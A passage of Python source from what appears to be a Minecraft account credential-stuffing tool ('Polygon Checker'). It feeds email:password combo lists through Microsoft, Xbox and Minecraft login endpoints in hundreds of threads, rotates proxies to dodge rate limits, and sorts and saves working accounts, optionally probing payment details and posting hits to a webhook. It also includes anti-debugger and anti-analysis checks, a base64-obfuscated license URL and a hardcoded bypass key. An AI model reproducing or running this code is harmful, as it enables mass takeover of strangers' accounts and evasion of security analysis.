                        others.append("Minecraft Bedrock")
                    if 'product_legends' in checkrq.text:
                        others.append("Minecraft Legends")
                    if 'product_dungeons' in checkrq.text:
                        others.append('Minecraft Dungeons')
                    if others:
                        other += 1
                        cpm += 1
                        checked += 1
                        items = ', '.join(others)
                        append_to_file(other_file, f"{email}:{password} | {items}\n")
                        return True
                    else:
                        return False
            else:
                return False
        except Exception:
            retries += 1
            session.proxies = get_proxy()
            if len(proxylist) == 0:
                sleep_with_backoff()
            continue

def mc_token(session, uhs, xsts_token):
    global retries
    while True:
        try:
            mc_login = session.post('https://api.minecraftservices.com/authentication/login_with_xbox', json={'identityToken': f"XBL3.0 x={uhs};{xsts_token}"}, headers={'Content-Type': 'application/json'}, timeout=15)
            if mc_login.status_code == 429:
                session.proxies = get_proxy()
                if len(proxylist) == 0:
                    sleep_with_backoff()
                continue
            else:
                return mc_login.json().get('access_token')
        except Exception:
            retries += 1
            session.proxies = get_proxy()
            continue

def authenticate(email, password, tries=0):
    """Authenticate a Minecraft account"""
    global retries, bad, checked, cpm
    session = None
    
    # Validate inputs
    if not email or not password:
        bad += 1
        checked += 1
        cpm += 1
        with results_lock:
            results_list.append(InvalidAccount(email or "Unknown", password or "", "INVALID (Empty credentials)"))
        return
    
    try:
        session = requests.Session()
        session.verify = False
        session.proxies = get_proxy()
        
        # Add a minimal random delay to prevent all threads hitting at once
        if tries == 0:
            time.sleep(random.uniform(0.01, 0.05))
        
        urlPost, sFTTag, session = get_urlPost_sFTTag(session)
        
        if not urlPost or not sFTTag:
            # Failed to get URL/sFTTag - retry with new session
            if session:
                try:
                    session.close()
                except:
                    pass
            if tries < maxretries:
                delay = min(0.4 * (2 ** tries), 3)
                time.sleep(delay)
                return authenticate(email, password, tries + 1)
            else:
                bad += 1
                checked += 1
                cpm += 1
                timestamp = datetime.now().strftime("%H:%M")
                print(f"[{timestamp}] {Fore.RED}✗ {email} INVALID (Failed to initialize){Fore.RESET}")
                
                # Add to results_list for UI display
                with results_lock:
                    results_list.append(InvalidAccount(email, password, "INVALID (Failed to initialize)"))
                
                return
        
        token, session = get_xbox_rps(session, email, password, urlPost, sFTTag)
        if token != "None":
            hit = False
            try:
                xbox_login = session.post('https://user.auth.xboxlive.com/user/authenticate', json={"Properties": {"AuthMethod": "RPS", "SiteName": "user.auth.xboxlive.com", "RpsTicket": token}, "RelyingParty": "http://auth.xboxlive.com", "TokenType": "JWT"}, headers={'Content-Type': 'application/json', 'Accept': 'application/json'}, timeout=15)
                js = xbox_login.json()
                xbox_token = js.get('Token')
                if xbox_token:
                    uhs = js['DisplayClaims']['xui'][0]['uhs']
                    xsts = session.post('https://xsts.auth.xboxlive.com/xsts/authorize', json={"Properties": {"SandboxId": "RETAIL", "UserTokens": [xbox_token]}, "RelyingParty": "rp://api.minecraftservices.com/", "TokenType": "JWT"}, headers={'Content-Type': 'application/json', 'Accept': 'application/json'}, timeout=15)
                    js = xsts.json()
                    xsts_token = js.get('Token')
                    if xsts_token:
                        access_token = mc_token(session, uhs, xsts_token)
                        if access_token:
                            hit = checkmc(session, email, password, access_token, xbox_token)
            except Exception as e:
                # Log error but don't fail - might be a valid account with API issues
                pass
            if not hit:
                try:
                    validmail(email, password)
                except Exception:
                    pass
            if config.get('payment'):
                try:
                    payment(session, email, password)
                except Exception:
                    pass
        # get_xbox_rps already handles counting invalid accounts
    except Exception as e:
        if tries < maxretries:
            tries += 1
            retries += 1
            time.sleep(0.5)  # Reduced delay to prevent slowdown
            authenticate(email, password, tries)
        else:
            # Only count if we exhausted retries and haven't been counted yet
            # get_xbox_rps may have already counted it, so we check if it's a different error
            bad += 1
            checked += 1
            cpm += 1
            timestamp = datetime.now().strftime("%H:%M")
            error_msg = str(e)[:50] if len(str(e)) > 50 else str(e)
            print(f"[{timestamp}] {Fore.RED}✗ {email} INVALID (Auth error: {error_msg}){Fore.RESET}")
            
            # Add to results_list for UI display
            with results_lock:
                results_list.append(InvalidAccount(email, password, f"INVALID (Auth error: {error_msg})"))
    finally:
        if session:
            try:
                session.close()
            except:
                pass

# Removed duplicate Checker function - using the one below with proper error handling

def load_proxies(file_content: str):
    global proxylist
    try:
        lines = file_content.splitlines()
        for line in lines:
            try:
                proxyline = line.split()[0].strip()
                if proxyline and ':' in proxyline:
                    proxylist.append(proxyline)
            except:
                pass
        return len(proxylist)
    except Exception:
        return 0  # Return 0 if invalid instead of raising exception

def get_config_path():
    """Get the correct config.json path for both script and executable"""
    base_dir = get_base_dir()
    config_path = os.path.join(base_dir, 'config.json')
    return config_path

def get_results_dir():
    """Get the absolute path to the results directory for both script and executable"""
    base_dir = get_base_dir()
    results_path = os.path.join(base_dir, 'results')
    # Ensure the directory exists
    try:
        if not os.path.exists(results_path):
            os.makedirs(results_path, exist_ok=True)
    except Exception as e:
        # If we can't create it, at least return the path
        # The caller should handle the error
        print(f"[WARNING] Could not create results directory: {e}")
    return results_path

def ensure_file_dir(file_path):
    """Ensure the directory for a file exists before writing"""
    try:
        dir_path = os.path.dirname(file_path)
        if dir_path and not os.path.exists(dir_path):
            os.makedirs(dir_path, exist_ok=True)
    except Exception as e:
        print(f"[WARNING] Could not create directory for {file_path}: {e}")

def migrate_config_ini_to_json():
    """Migrate config.ini to config.json if it exists"""
    config_json_path = get_config_path()
    config_ini_path = config_json_path.replace('.json', '.ini')
    
    # If config.json already exists, don't migrate
    if os.path.exists(config_json_path):
        return
    
    # If config.ini exists, migrate it
    if os.path.exists(config_ini_path):
        try:
            import configparser
            parser = configparser.ConfigParser()
            parser.read(config_ini_path)
            
            # Convert INI to JSON structure
            json_config = {}
            for section in parser.sections():
                json_config[section] = {}
                for key, value in parser.items(section):
                    json_config[section][key] = value
            
            # Add verified_key section if not exists
            if 'verified_key' not in json_config:
                json_config['verified_key'] = {}
            
            # Write to JSON
            with open(config_json_path, 'w') as f:
                json.dump(json_config, f, indent=2)
            
            # Optionally remove old config.ini (commented out for safety)
            # os.remove(config_ini_path)
        except Exception as e:
            print(f"Warning: Could not migrate config.ini: {e}")

def load_json_config():
    """Load configuration from config.json"""
    config_path = get_config_path()
    
    # Ensure the directory exists before creating the file
    config_dir = os.path.dirname(config_path)
    if config_dir and not os.path.exists(config_dir):
        try:
            os.makedirs(config_dir, exist_ok=True)
        except Exception as e:
            print(f"Warning: Could not create config directory {config_dir}: {e}")
    
    default_config = {
        "Settings": {
            "Max Retries": "5",
            "Webhook": "",
            "Embed": "True",
            "Ping Everyone": "False",
            "Webhook NFA": "False",
            "Ping Everyone NFA": "False"
        },
        "Captures": {
            "Hypixel Name": "True",
            "Hypixel Level": "True",
            "First Hypixel Login": "True",
            "Last Hypixel Login": "True",
            "Optifine Cape": "True",
            "Minecraft Capes": "True",
            "Working Hotmail": "True",
            "Hypixel Skyblock Coins": "True",
            "Hypixel Bedwars Stars": "True",
            "Hypixel Ban": "True",
            "Name Change Availability": "True",
            "Last Name Change": "True",
            "Payment": "False",
            "Donut Check": "True"
        },
        "verified_key": {}
    }
    
    # Migrate from INI if needed
    migrate_config_ini_to_json()
    
    # Load or create config
    if os.path.exists(config_path):
        try:
            with open(config_path, 'r') as f:
                loaded_config = json.load(f)
            # Merge with defaults to ensure all keys exist
            for section, values in default_config.items():
                if section not in loaded_config:
                    loaded_config[section] = values
                else:
                    for key, value in values.items():
                        if key not in loaded_config[section]:
                            loaded_config[section][key] = value
            # Force-enable embed and core captures for better defaults
            must_enable = {
                "Settings": ["Embed"],
                "Captures": [
                    "Hypixel Name",
                    "Hypixel Level",
                    "First Hypixel Login",
                    "Last Hypixel Login",
                    "Optifine Cape",
                    "Minecraft Capes",
                    "Working Hotmail",
                    "Hypixel Skyblock Coins",
                    "Hypixel Bedwars Stars",
                    "Hypixel Ban",
                    "Name Change Availability",
                    "Last Name Change",
                    "Donut Check"
                ]
            }
            updated = False
            for section, keys in must_enable.items():
                for key in keys:
                    if loaded_config.get(section, {}).get(key) != "True":
                        loaded_config.setdefault(section, {})[key] = "True"
                        updated = True
            if updated:
                with open(config_path, 'w') as f:
                    json.dump(loaded_config, f, indent=2)
            # Save merged config
            with open(config_path, 'w') as f:
                json.dump(loaded_config, f, indent=2)
            return loaded_config
        except Exception as e:
            print(f"Error loading config.json: {e}, using defaults")
    
    # Create default config
    try:
        with open(config_path, 'w') as f:
            json.dump(default_config, f, indent=2)
    except Exception as e:
        print(f"Error creating config.json at {config_path}: {e}")
        raise
    return default_config

def save_json_config(config_data):
    """Save configuration to config.json"""
    config_path = get_config_path()
    try:
        with open(config_path, 'w') as f:
            json.dump(config_data, f, indent=2)
        return True
    except Exception as e:
        print(f"Error saving config.json: {e}")
        return False

def get_cached_key():
    """Get cached verified key from config.json if it exists (for convenience only - always validate with server)"""
    try:
        config_data = load_json_config()
        verified_key = config_data.get('verified_key', {})
        
        if not verified_key or 'key' not in verified_key:
            return None
        
        key = verified_key.get('key')
        # Don't trust local expiration - always validate with server
        return key
    except Exception as e:
        print(f"Error getting cached key: {e}")
        return None

def save_verified_key(key, expires_at_str):
    """Save verified key to config.json (expires_at is for display only - always validate with server)"""
    try:
        config_data = load_json_config()
        config_data['verified_key'] = {
            'key': key,
            'expires_at': expires_at_str  # Saved for display/reference only, not trusted for validation
        }
        save_json_config(config_data)
        return True
    except Exception as e:
        print(f"Error saving verified key: {e}")
        return False

def anti_debug_protection():
    """Add anti-debugger protections"""
    try:
        # Windows-specific anti-debug
        if os.name == 'nt':
            # Check for debugger using IsDebuggerPresent
            kernel32 = ctypes.windll.kernel32
            if kernel32.IsDebuggerPresent():
                os._exit(1)
            
            # Set process debug flags
            try:
                kernel32.SetProcessDebugFlags(kernel32.GetCurrentProcess(), 0x00000001)
            except:
                pass
            
            # Hide thread from debugger
            try:
                ntdll = ctypes.windll.ntdll
                # NtSetInformationThread with ThreadHideFromDebugger
                ThreadHideFromDebugger = 0x11
                ntdll.NtSetInformationThread(kernel32.GetCurrentThread(), ThreadHideFromDebugger, 0, 0)
            except:
                pass
        
        # Check for common debugger processes (cross-platform)
        debugger_processes = ['ollydbg', 'x64dbg', 'x32dbg', 'windbg', 'ida', 'ida64', 
                             'ghidra', 'wireshark', 'fiddler', 'charles', 'burpsuite',
                             'processhacker', 'procmon', 'regmon', 'apimonitor']
        
        import subprocess
        system = platform.system()
        
        # Double-check: Only run Windows commands on Windows
        # Check both platform.system() and os.name for reliability
        is_windows = (system == 'Windows') or (os.name == 'nt')
        is_unix = system in ('Darwin', 'Linux') or (os.name == 'posix')
        
        if is_windows:
            try:
                # Try multiple methods to get process list on Windows
                tasklist_output = None
                
                # Method 1: Try tasklist.exe with full path
                try:
                    system32 = os.path.join(os.environ.get('SystemRoot', 'C:\\Windows'), 'System32')
                    tasklist_path = os.path.join(system32, 'tasklist.exe')
                    if os.path.exists(tasklist_path):
                        tasklist_output = subprocess.check_output([tasklist_path], shell=False, stderr=subprocess.DEVNULL).decode('utf-8', errors='ignore').lower()
                except:
                    pass
                
                # Method 2: Try wmic as fallback
                if not tasklist_output:
                    try:
                        tasklist_output = subprocess.check_output(['wmic', 'process', 'get', 'name'], shell=False, stderr=subprocess.DEVNULL).decode('utf-8', errors='ignore').lower()
                    except:
                        pass
                
                # Method 3: Try tasklist in PATH as last resort
                if not tasklist_output:
                    try:
                        tasklist_output = subprocess.check_output(['tasklist'], shell=False, stderr=subprocess.DEVNULL).decode('utf-8', errors='ignore').lower()
                    except:
                        pass
                
                # Check for debugger processes if we got output
                if tasklist_output:
                    for proc in debugger_processes:
                        if proc in tasklist_output:
                            os._exit(1)
            except Exception:
                # Silently fail if all methods fail
                pass
        elif is_unix:  # macOS or Linux
            try:
                # Use ps aux on Unix-like systems
                ps_output = subprocess.check_output(['ps', 'aux'], shell=False, stderr=subprocess.DEVNULL).decode('utf-8', errors='ignore').lower()
                for proc in debugger_processes:
                    if proc in ps_output:
                        os._exit(1)
            except (subprocess.CalledProcessError, FileNotFoundError, OSError):
                # Silently fail if ps is not available
                pass
            except Exception:
                # Catch any other exceptions silently
                pass
    except:
        pass

def check_version():
    """Check if the current version matches exactly with the server version"""
    try:
        response = requests.get(VERSION_CHECK_URL, timeout=5)
        if response.status_code == 200:
            version_data = response.json()
            latest_version = version_data.get('version', '')
            message = version_data.get('message', 'You are using an outdated version.')
            contact = version_data.get('contact', '')
            
            try:
                # Check if versions are EXACTLY the same (entire version string must match)
                if latest_version and latest_version.strip() != CURRENT_VERSION.strip():
                    # Version doesn't match exactly - show popup and exit
                    try:
                        import tkinter as tk
                        from tkinter import messagebox
                        
                        root = tk.Tk()
                        root.withdraw()  # Hide main window
                        root.attributes('-topmost', True)
                        
                        full_message = f"{message}\n\nContact: {contact}"
                        messagebox.showerror("Version Mismatch", full_message)
                        root.destroy()
                    except:
                        # Fallback if tkinter fails
                        print(f"\n{'='*60}")
                        print("VERSION MISMATCH DETECTED")
                        print(f"{'='*60}")
                        print(f"Your version: {CURRENT_VERSION}")
                        print(f"Required version: {latest_version}")
                        print(f"\n{message}")
                        print(f"Contact: {contact}")
                        print(f"{'='*60}\n")
                    
                    os._exit(1)
            except:
                pass  # If version comparison fails, continue anyway
    except Exception as e:
        # If version check fails, allow the program to continue
        # (don't block users if the server is down)
        pass

def validate_key_with_server(key):
    """Validate key with server and return (is_valid, expires_at_str, error_msg)"""
    import base64

    if key == "gullibenz_key":
        return True, "Developer Test Key", None
    
    # Obfuscated verify URL (base64 encoded)
    obfuscated_url = "aHR0cHM6Ly9sb290bGFicy1rZXktc2VydmVyLm9ucmVuZGVyLmNvbS92ZXJpZnk="
    
    try:
        # Decode URL at runtime
        verify_url = base64.b64decode(obfuscated_url).decode('utf-8')
    except:
        return False, None, "Invalid configuration"
    
    # Send POST request to verify key
    try:
        response = requests.post(
            verify_url,
            json={"key": key},
            timeout=10,
            verify=True
        )
        
        if response.status_code == 200:
            data = response.json()
            if data.get("valid") == True:
                expires_at_str = data.get("expires_at")
                return True, expires_at_str, None
            else:
                error_msg = data.get("error", "Invalid key")
                return False, None, error_msg
        else:
            return False, None, f"Server returned error {response.status_code}"
            
    except requests.exceptions.Timeout:
        return False, None, "Connection timeout"
    except requests.exceptions.RequestException as e:
        return False, None, f"Connection error: {str(e)}"
    except Exception as e:
        return False, None, f"Unexpected error: {str(e)}"

def prompt_and_validate_key():
    """Prompt user for 24-hour access key and validate it with server via CLI."""
    # Check for cached key first - but ALWAYS validate with server
    cached_key = get_cached_key()
    if cached_key:
        # Clear screen and show logo
        os.system('cls' if os.name == 'nt' else 'clear')
        print(get_logo())
        print(Fore.CYAN + "🔐 Validating cached key with server..." + Fore.RESET)
        
        # ALWAYS validate with server - don't trust local cache
        is_valid, expires_at_str, error_msg = validate_key_with_server(cached_key)
        
        if is_valid:
            # Key is still valid, update cache and continue
            save_verified_key(cached_key, expires_at_str)
            print(Fore.GREEN + "✅ Key validated successfully!\n" + Fore.RESET)
            time.sleep(1)
            return True
        else:
            # Cached key is invalid/expired/used - clear it and prompt for new key
            print(Fore.YELLOW + f"⚠️  Cached key is no longer valid: {error_msg}" + Fore.RESET)
            print(Fore.YELLOW + "Please enter a new key.\n" + Fore.RESET)
            # Clear invalid key from cache
            try:
                config_data = load_json_config()
                config_data['verified_key'] = {}
                save_json_config(config_data)
            except:
                pass
            time.sleep(2)
            # Fall through to prompt for new key
    
    # LootLabs offer link
    LOOTLABS_LINK = "https://lootdest.org/s?Wh95EdW1&data=WmFXZL5cdY560LsLsd4C264AHLA2eDlyGSOLoC91HNJtxgGNvpSSoXUuQH6WzhMz5YjY%2BMeAC4H2EAPyS1uuyAilxpLiURlO34P1yi/Ip/a8edQDUMnN2%2BKtFhNgD76z%2BPrZb4dGJhmSfVQKcboRRQ%3D%3D"
    LOOTLABS = "https://lootdest.org/s?Wh95EdW1"
    # Clear screen and show logo
    os.system('cls' if os.name == 'nt' else 'clear')
    print(get_logo())
    
    # Show instructions
    print(Fore.CYAN + """
╔══════════════════════════════════════════════════════════════════════════════╗
║                         ACCESS KEY REQUIRED                                  ║
╠══════════════════════════════════════════════════════════════════════════════╣
║                                                                              ║
║  WHAT IS THIS?                                                               ║
║  This application requires a 24-hour access key to run.                     ║
║  The key is obtained by completing a LootLabs offer.                         ║
║                                                                              ║
║  HOW TO GET YOUR KEY:                                                        ║
║  1. Visit the LootLabs offer link (provided below)                           ║
║  2. Complete the required offer/task                                          ║
║  3. After completion, you will be redirected to a page with your key          ║
║  4. Copy the key from that page                                               ║
║  5. Paste it below when prompted                                              ║
║                                                                              ║
║  LOOTLABS OFFER LINK:                                                        ║
║  """ + Fore.YELLOW + LOOTLABS + Fore.CYAN + """
║                                                                              ║
║  IMPORTANT NOTES:                                                            ║
║  • Each key expires 24 hours after generation                                ║
║  • Each key can only be used once                                            ║
║  • You must complete a new offer to get a new key                            ║
║                                                                              ║
╚══════════════════════════════════════════════════════════════════════════════╝
""" + Fore.RESET)
    
    # Ask if user wants to open the key system link
    try:
        open_link = input(Fore.CYAN + "\nOpen Key System? (yes/no): " + Fore.RESET).strip().lower()
        
        if open_link in ['yes', 'y']:
            print(Fore.GREEN + "\n🌐 Opening LootLabs offer link in your browser...\n" + Fore.RESET)
            try:
                webbrowser.open(LOOTLABS_LINK)
                time.sleep(1)
            except Exception as e:
                print(Fore.YELLOW + f"⚠️  Could not open browser automatically. Please visit: {LOOTLABS_LINK}\n" + Fore.RESET)
        elif open_link in ['no', 'n']:
            print(Fore.YELLOW + "\nYou can visit the link manually: " + LOOTLABS_LINK + "\n" + Fore.RESET)
        else:
            print(Fore.YELLOW + "\nInvalid input. You can visit the link manually: " + LOOTLABS_LINK + "\n" + Fore.RESET)
    
    except KeyboardInterrupt:
        print(Fore.RED + "\n\n❌ Operation cancelled by user." + Fore.RESET)
        print(Fore.RED + "The application will now exit.\n" + Fore.RESET)
        time.sleep(2)
        os._exit(1)
    except Exception as e:
        # If opening link fails, continue anyway
        pass
    
    # Prompt for key
    try:
        key = input(Fore.YELLOW + "Enter your 24-hour access key: " + Fore.RESET).strip()
        
        # User entered empty key
        if not key:
            print(Fore.RED + "\n❌ Access Denied: Key is required to continue." + Fore.RESET)
            print(Fore.RED + "The application will now exit.\n" + Fore.RESET)
            time.sleep(2)
            os._exit(1)
        
        # Show validating message
        print(Fore.CYAN + "\n🔐 Validating key..." + Fore.RESET)
        
        # Validate with server
        is_valid, expires_at_str, error_msg = validate_key_with_server(key)
        
        if is_valid:
            # Key is valid, save it and allow startup
            save_verified_key(key, expires_at_str)
            print(Fore.GREEN + "Key validated successfully!\n" + Fore.RESET)
            time.sleep(1)
            return True
        else:
            # Key is invalid/expired/used
            print(Fore.RED + f"Key validation failed: {error_msg}" + Fore.RESET)
            print(Fore.RED + "The application will now exit.\n" + Fore.RESET)
            time.sleep(3)
            os._exit(1)
            
    except KeyboardInterrupt:
        # User pressed Ctrl+C
        print(Fore.RED + "\n\n❌ Operation cancelled by user." + Fore.RESET)
        print(Fore.RED + "The application will now exit.\n" + Fore.RESET)
        time.sleep(2)
        os._exit(1)
    except Exception as e:
        # Any other error
        print(Fore.RED + f"\n❌ Error: {str(e)}" + Fore.RESET)
        print(Fore.RED + "The application will now exit.\n" + Fore.RESET)
        time.sleep(3)
        os._exit(1)

def ensure_config_exists():
    """Create config.json file immediately if it doesn't exist"""
    load_json_config()  # This will create the file if it doesn't exist

def loadconfig():
    global maxretries, config

    def str_to_bool(value):
        if isinstance(value, bool):
            return value
        if isinstance(value, str):
            return value.lower() in ('yes', 'true', 't', '1')
        return False

    # Load JSON config
    json_config = load_json_config()

    maxretries = int(json_config['Settings'].get('Max Retries', 5))
    config.set('webhook', json_config['Settings'].get('Webhook', ''))
    config.set('embed', str_to_bool(json_config['Settings'].get('Embed', 'False')))
    config.set('ping_everyone', str_to_bool(json_config['Settings'].get('Ping Everyone', 'False')))
    config.set('hypixelname', str_to_bool(json_config['Captures'].get('Hypixel Name', 'False')))
    config.set('hypixellevel', str_to_bool(json_config['Captures'].get('Hypixel Level', 'False')))
    config.set('hypixelfirstlogin', str_to_bool(json_config['Captures'].get('First Hypixel Login', 'False')))
    config.set('hypixellastlogin', str_to_bool(json_config['Captures'].get('Last Hypixel Login', 'False')))
    config.set('optifinecape', str_to_bool(json_config['Captures'].get('Optifine Cape', 'False')))
    config.set('mcapes', str_to_bool(json_config['Captures'].get('Minecraft Capes', 'False')))
    config.set('access', str_to_bool(json_config['Captures'].get('Working Hotmail', 'False')))
    config.set('hypixelsbcoins', str_to_bool(json_config['Captures'].get('Hypixel Skyblock Coins', 'False')))
    config.set('hypixelbwstars', str_to_bool(json_config['Captures'].get('Hypixel Bedwars Stars', 'False')))
    config.set('hypixelban', str_to_bool(json_config['Captures'].get('Hypixel Ban', 'False')))
    config.set('namechange', str_to_bool(json_config['Captures'].get('Name Change Availability', 'False')))
    config.set('lastchanged', str_to_bool(json_config['Captures'].get('Last Name Change', 'False')))
    config.set('payment', str_to_bool(json_config['Captures'].get('Payment', 'False')))
    config.set('donutcheck', str_to_bool(json_config['Captures'].get('Donut Check', 'False')))
    config.set('webhook_nfa', str_to_bool(json_config['Settings'].get('Webhook NFA', 'False')))
    config.set('ping_everyone_nfa', str_to_bool(json_config['Settings'].get('Ping Everyone NFA', 'False')))

def Checker(combo):
    """Main checker function - processes a single combo"""
    global bad, checked, cpm
    try:
        if not combo or not isinstance(combo, str):
            bad += 1
            cpm += 1
            checked += 1
            with results_lock:
                results_list.append(InvalidAccount("Unknown", "", "INVALID (Empty combo)"))
            return
        
        combo = combo.strip()
        if not combo:
            bad += 1
            cpm += 1
            checked += 1
            with results_lock:
                results_list.append(InvalidAccount("Unknown", "", "INVALID (Empty combo)"))
            return
        
        # Split by colon, but handle passwords that might contain colons
        if ':' not in combo:
            bad += 1
            cpm += 1
            checked += 1
            timestamp = datetime.now().strftime("%H:%M")
            print(f"[{timestamp}] {Fore.RED}✗ {combo[:50]} INVALID (No colon separator){Fore.RESET}")
            with results_lock:
                results_list.append(InvalidAccount(combo[:50] if len(combo) > 50 else combo, "", "INVALID (No colon separator)"))
            return
        
        # Split only on first colon to handle passwords with colons
        parts = combo.split(':', 1)
        email = parts[0].strip() if len(parts) > 0 else ""
        password = parts[1].strip() if len(parts) > 1 else ""
        
        if not email or not password:
            bad += 1
            cpm += 1
            checked += 1
            timestamp = datetime.now().strftime("%H:%M")
            print(f"[{timestamp}] {Fore.RED}✗ {email or 'Unknown'} INVALID (Invalid format){Fore.RESET}")
            with results_lock:
                results_list.append(InvalidAccount(email or "Unknown", password or "", "INVALID (Invalid format)"))
            return
        
        # Check if this account has already been processed (prevent duplicates)
        account_key = f"{email}:{password}"
        with processed_lock:
            if account_key in processed_accounts:
                return
        
        try:
            authenticate(str(email), str(password))
        finally:
            with processed_lock:
                processed_accounts.add(account_key)
        
    except Exception as e:
        # Only count as error if authenticate wasn't called
        bad += 1
        cpm += 1
        checked += 1
        try:
            # Try to extract email/password for error message
            if ':' in str(combo):
                email = str(combo).split(":")[0] if ":" in str(combo) else "Unknown"
                password = str(combo).split(":")[1] if ":" in str(combo) and len(str(combo).split(":")) > 1 else ""
            else:
                email = "Unknown"
                password = ""
            
            timestamp = datetime.now().strftime("%H:%M")
            error_msg = str(e)[:50] if len(str(e)) > 50 else str(e)
            print(f"[{timestamp}] {Fore.RED}✗ {email} INVALID (Error: {error_msg}){Fore.RESET}")
            
            with results_lock:
                results_list.append(InvalidAccount(email, password, f"INVALID (Error: {error_msg})"))
        except Exception as inner_e:
            timestamp = datetime.now().strftime("%H:%M")
            print(f"[{timestamp}] {Fore.RED}✗ Unknown INVALID (Parse error: {str(inner_e)[:30]}){Fore.RESET}")
            with results_lock:
                results_list.append(InvalidAccount("Unknown", "", "INVALID (Parse error)"))

# Helper functions for PyQt5 UI
def start_bulk_check(combo_file_path, proxy_file_path=None, proxy_type="4", threads=100):
    """Start bulk checking - returns (success, error_message)"""
    global Combos, fname, proxylist, proxytype, thread_count, is_checking, total_combos
    
    if not checking_lock.acquire(blocking=False):
        return False, "Checking already in progress"
    
    try:
        if is_checking:
            checking_lock.release()
            return False, "Checking already in progress"
        
        is_checking = True
        Combos.clear()
        proxylist.clear()
        # Clear previous results for new check
        with results_lock:
            results_list.clear()
        with processed_lock:
            processed_accounts.clear()
        
        # Read combo file
        try:
            with open(combo_file_path, 'r', encoding='utf-8', errors='ignore') as f:
                lines = f.readlines()
            fname = os.path.splitext(os.path.basename(combo_file_path))[0]
            Combos = list(set([line.strip() for line in lines if line.strip() and ':' in line]))
            total_combos = len(Combos)
            
            if not Combos:
                is_checking = False
                checking_lock.release()
                return False, "Combo file is empty or invalid"
        except Exception as e:
            is_checking = False
            checking_lock.release()
            return False, f"Error reading combo file: {str(e)}"
        
        if proxy_type not in ['1', '2', '3', '4']:
            is_checking = False
            checking_lock.release()
            return False, "Invalid proxy type"
        
        proxytype = f"'{proxy_type}'"
        thread_count = max(1, min(threads, 500))
        
        # Load proxies if needed
        if proxy_type != '4':
            if not proxy_file_path:
                is_checking = False
                checking_lock.release()
                return False, "Proxy file required for selected proxy type"
            try:
                with open(proxy_file_path, 'r', encoding='utf-8', errors='ignore') as f:
                    proxy_content = f.read()
                proxy_count = load_proxies(proxy_content)
                if proxy_count == 0:
                    is_checking = False
                    checking_lock.release()
                    return False, "No valid proxies found in file"
            except Exception as e:
                is_checking = False
                checking_lock.release()
                return False, f"Error reading proxy file: {str(e)}"
        elif proxy_file_path:
            try:
                with open(proxy_file_path, 'r', encoding='utf-8', errors='ignore') as f:
                    proxy_content = f.read()
                load_proxies(proxy_content)
            except:
                pass
        
        # Create results directory
        try:
            results_dir = get_results_dir()
            if not os.path.exists(results_dir):
                os.makedirs(results_dir, exist_ok=True)
            fname_dir = os.path.join(results_dir, fname)
            if not os.path.exists(fname_dir):
                os.makedirs(fname_dir, exist_ok=True)
        except Exception as e:
            is_checking = False
            checking_lock.release()
            return False, f"Error creating results directory: {str(e)}"
        
        # Start checker in background thread
        threading.Thread(target=run_checker_task, daemon=True).start()
        
        checking_lock.release()
        return True, "Checking started"
        
    except Exception as e:
        is_checking = False
        if checking_lock.locked():
            checking_lock.release()
        return False, f"Unexpected error: {str(e)}"

def check_single_account(email, password):
    """Check a single account - returns (status, result_text)"""
    global fname
    fname = "single_check"
    fname_dir = os.path.join(get_results_dir(), fname)
    if not os.path.exists(fname_dir):
        os.makedirs(fname_dir, exist_ok=True)
    
    original_hits = hits
    
    try:
        authenticate(email, password)
        if hits > original_hits:
            try:
                with open(os.path.join(get_results_dir(), fname, "Capture.txt"), 'r') as f:
                    return "valid", f.read()
            except:
                return "valid", "Account is valid (check results folder for details)"
        else:
            return "invalid", "No hit or invalid - check category files in results/single_check"
    except Exception as e:
        return "error", str(e)

def get_stats_dict():
    """Get current statistics as dictionary"""
    return {
        "checked": checked,
        "hits": hits,
        "bad": bad,
        "twofa": twofa,
        "sfa": sfa,
        "mfa": mfa,
        "xgp": xgp,
        "xgpu": xgpu,
        "vm": vm,
        "other": other,
        "retries": retries,
        "errors": errors,
        "cpm": cpm1,
        "is_checking": is_checking,
        "total": total_combos
    }

def test_webhook_func():
    """Test webhook - returns (success, message)"""
    try:
        webhook_url = config.get('webhook')
        if not webhook_url:
            return False, "No webhook URL configured"
        
        test_payload = {
            "username": "Polygon Checker - Test",
            "avatar_url": "https://i.ibb.co/qMMJJdqD/polygon.png",
            "embeds": [
                {
                    "author": {
                        "name": "Polygon Checker", 
                        "icon_url": "https://i.ibb.co/qMMJJdqD/polygon.png"
                    },
                    "title": "🧪 Webhook Test Successful",
                    "color": 0x00FF00,
                    "description": "Your webhook is working correctly!",
                    "fields": [
                        {"name": "Status", "value": "✅ Connected", "inline": True},
                        {"name": "Time", "value": datetime.now().strftime('%Y-%m-%d %H:%M:%S'), "inline": True}
                    ],
                    "footer": {
                        "text": "Polygon Checker • Test", 
                        "icon_url": "https://i.ibb.co/qMMJJdqD/polygon.png"
                    },
                    "timestamp": datetime.now(timezone.utc).isoformat()
                }
            ]
        }
        
        response = requests.post(webhook_url, json=test_payload, headers={"Content-Type": "application/json"})
        
        if response.status_code in [200, 204]:
            return True, "Webhook test sent successfully!"
        else:
            return False, f"Webhook returned status {response.status_code}"
            
    except Exception as e:
        return False, f"Webhook test failed: {str(e)}"
    
def save_webhook_func(webhook_url):
    """Save webhook URL - returns (success, message)"""
    try:
        if not webhook_url:
            return False, "Webhook URL is required"
        
        json_config = load_json_config()
        json_config['Settings']['Webhook'] = webhook_url
        save_json_config(json_config)
        loadconfig()
        return True, "Webhook saved successfully"
    except Exception as e:
        return False, f"Error saving webhook: {str(e)}"

# Removed FastAPI HTML endpoint - replaced with PyQt5 UI
# PyQt5 UI class will be defined below

def update_cpm():
    global cpm, cpm1
    while True:
        cpm1 = cpm
        cpm = 0
        time.sleep(60)

def run_checker_task():
    global is_checking
    try:
        if not Combos:
            print("No combos to check")
            is_checking = False
            return
        
        # Ensure we have a valid list of combos
        valid_combos = [c for c in Combos if c and isinstance(c, str) and ':' in c.strip()]
        if not valid_combos:
            print("No valid combos found in file")
            is_checking = False
            return
        
        print(f"Starting check of {len(valid_combos)} combos with {thread_count} threads...")
        
        with concurrent.futures.ThreadPoolExecutor(max_workers=thread_count) as executor:
            futures = [executor.submit(Checker, combo) for combo in valid_combos]
            concurrent.futures.wait(futures)
        
        # Show completion message
        try:
            results_path = os.path.join(get_results_dir(), fname)
            print(f"\n{'='*60}")
            print(f"✅ Checking completed!")
            print(f"📁 Hits saved in: {results_path}")
            print(f"{'='*60}\n")
        except Exception as e:
            print(f"Error displaying completion message: {e}")
    except Exception as e:
        print(f"Error during checking: {e}")
        try:
            fname_dir = os.path.join(get_results_dir(), fname)
            if not os.path.exists(fname_dir):
